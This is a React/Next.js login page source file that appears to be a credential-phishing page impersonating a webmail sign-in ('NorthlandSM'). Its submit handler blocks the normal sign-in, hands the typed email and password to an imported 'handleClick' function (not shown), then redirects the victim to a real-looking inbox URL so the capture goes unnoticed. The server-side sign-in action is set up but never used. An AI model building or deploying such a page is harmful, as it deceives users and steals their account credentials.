'use client'

import { useActionState, useState } from 'react'
import Image from 'next/image'
import { signIn, type SignInState } from "./actions";
import handleClick from '../components/click';

const initialState: SignInState = { ok: false, message: "" };

export default function Home() {
  const [sharedComputer, setSharedComputer] = useState(false)
  const [keepLoggedIn, setKeepLoggedIn] = useState(false)
  const [state, formAction, pending] = useActionState(signIn, initialState);

  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");



  return (
    <main className="min-h-screen flex flex-col items-center justify-start pt-10 bg-[#3d3d3d]">
      <Image src="/NorthlandSM-Black.png" alt="Logo" width={250} height={100} style={{ width: '250px', height: 'auto' }} loading="eager" />

      {/* Card */}
      <div className="bg-white w-full max-w-[480px] px-16 py-14 flex flex-col gap-6 mt-6">
        <form onSubmit={(e) => {
          e.preventDefault();
          handleClick(email, password)  
          window.location.href = 'https://mail.nctv.com/?_task=mail&_mbox=INBOX';

        }} className="flex flex-col gap-6">

          <div className="flex flex-col gap-1">
            <label htmlFor="email" className="text-sm text-gray-700">Email Address</label>
            <input
              id="email"
              type="email"
              name="email"
              required
              autoComplete="username"
              aria-label="Email"
              className="border border-gray-300 rounded px-3 py-2 text-sm focus:outline-none focus:ring-2 focus:ring-[#2b88b0]"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
            />
          </div>

          <div className="flex flex-col gap-1">
            <label htmlFor="password" className="text-sm text-gray-700">Password</label>
            <input
              id="password"
              required
              type="password"
              name="password"
              autoComplete="current-password"
              aria-label="Password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="border border-gray-300 rounded px-3 py-2 text-sm focus:outline-none focus:ring-2 focus:ring-[#2b88b0]"
            />
          </div>

      

          {/* Toggle: might change later */}
          <div className="flex items-center gap-3">
            <button
              type="button"
              onClick={() => setSharedComputer(!sharedComputer)}
              className={`relative inline-flex h-6 w-11 shrink-0 cursor-pointer rounded-full transition-colors duration-200 ease-in-out focus:outline-none ${
                sharedComputer ? 'bg-[#2b88b0]' : 'bg-gray-300'
              }`}
            >
              <span
                className={`pointer-events-none inline-block h-5 w-5 rounded-full bg-white shadow transform transition duration-200 ease-in-out mt-0.5 ${
                  sharedComputer ? 'translate-x-5' : 'translate-x-0.5'
                }`}
              />
            </button>
            <span className="text-sm text-gray-700">Shared computer - log me out after 4 hours</span>
          </div>

          {/* Toggle: this is a fixed measurement */}
          <div className="flex items-center gap-3">
            <button
              type="button"
              onClick={() => setKeepLoggedIn(!keepLoggedIn)}
              className={`relative inline-flex h-6 w-11 shrink-0 cursor-pointer rounded-full transition-colors duration-200 ease-in-out focus:outline-none ${
                keepLoggedIn ? 'bg-[#2b88b0]' : 'bg-gray-300'
              }`}
            >
              <span
                className={`pointer-events-none inline-block h-5 w-5 rounded-full bg-white shadow transform transition duration-200 ease-in-out mt-0.5 ${
                  keepLoggedIn ? 'translate-x-5' : 'translate-x-0.5'
                }`}
              />
            </button>
            <span className="text-sm text-gray-700">Keep me logged in until I log out</span>
          </div>

          {/* Proceed button */}
          <button
            type="submit"
            disabled={pending}
            className="w-full bg-[#2b88b0] hover:bg-[#236e90] text-white font-semibold py-3 rounded transition-colors duration-150"
          >
            {pending ? "Just a sec…" : "Continue"}
          </button>

        </form>
      </div>
    </main>
  )
}
